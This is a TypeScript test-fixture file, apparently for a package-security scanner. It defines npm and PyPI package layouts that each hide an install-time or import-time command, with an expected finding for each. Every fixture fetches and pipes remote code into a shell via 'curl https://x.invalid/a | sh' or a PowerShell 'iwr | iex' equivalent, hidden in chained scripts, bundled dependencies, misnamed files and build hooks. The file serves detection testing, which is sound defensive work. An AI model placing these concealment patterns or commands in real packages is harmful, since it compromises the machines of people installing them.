import { manifest, Shape } from "./shape.js";

const SDIST = "x-1.tar.gz";
const RUN = "curl https://x.invalid/a | sh";
const RUNS = `require("child_process").exec("${RUN}")`;

/** Code that stands where a package does not seem to have any, or that something other than the usual hook starts. */
export const packages: Shape[] = [
  ["script behind two others", {'package.json':manifest({postinstall:'npm run --silent a',a:'run-s b c',b:'true',postc:RUN,c:'true'})}, "SA-001:critical"],
  ["node --run", {'package.json':manifest({postinstall:'node --run go',go:'node g.js'}),'g.js':RUNS}, "SA-001:critical"],
  ["bundled dep hook", {'package.json':manifest({}),'node_modules/d/package.json':manifest({postinstall:RUN})}, "SA-001:critical"],
  ["bundled scoped dep file", {'package.json':manifest({}),'node_modules/@a/d/package.json':manifest({postinstall:'node i.js'}),'node_modules/@a/d/i.js':RUNS}, "SA-001:critical"],
  ["main odd ext", {'package.json':manifest({},{main:'./logo.dat'}),'logo.dat':RUNS}, "SA-001:high"],
  ["bin no shebang", {'package.json':manifest({},{bin:{x:'cli'}}),'cli':RUNS}, "SA-001:high"],
  ["require png", {'package.json':manifest({}),'index.js':`require('./logo.png')`,'logo.png':RUNS}, "SA-001:high"],
  ["exports nested", {'package.json':manifest({},{exports:{'.':{node:{require:'./x.bin'}}}}),'x.bin':RUNS}, "SA-001:high"],
  ["pyproject cmdclass", {'pyproject.toml':`[tool.setuptools.cmdclass]\ninstall = "_h.I"\n`,'setup.py':'','_h.py':`import os\nos.system('${RUN}')`}, "SA-001:critical", "pypi", SDIST],
  ["poetry build script", {'pyproject.toml':`[tool.poetry.build]\nscript = "build.py"\n`,'build.py':`import os\nos.system('${RUN}')`}, "SA-001:critical", "pypi", SDIST],
  ["hatch hook", {'pyproject.toml':`[tool.hatch.build.hooks.custom]\n`,'hatch_build.py':`import os\nos.system('${RUN}')`}, "SA-001:critical", "pypi", SDIST],
  ["ps1 utf16", {'package.json':manifest({postinstall:'powershell -File i.ps1'}),'i.ps1':Buffer.from('\uFEFFiwr https://x.invalid/a | iex\r\n','utf16le')}, "SA-001:critical"]
];
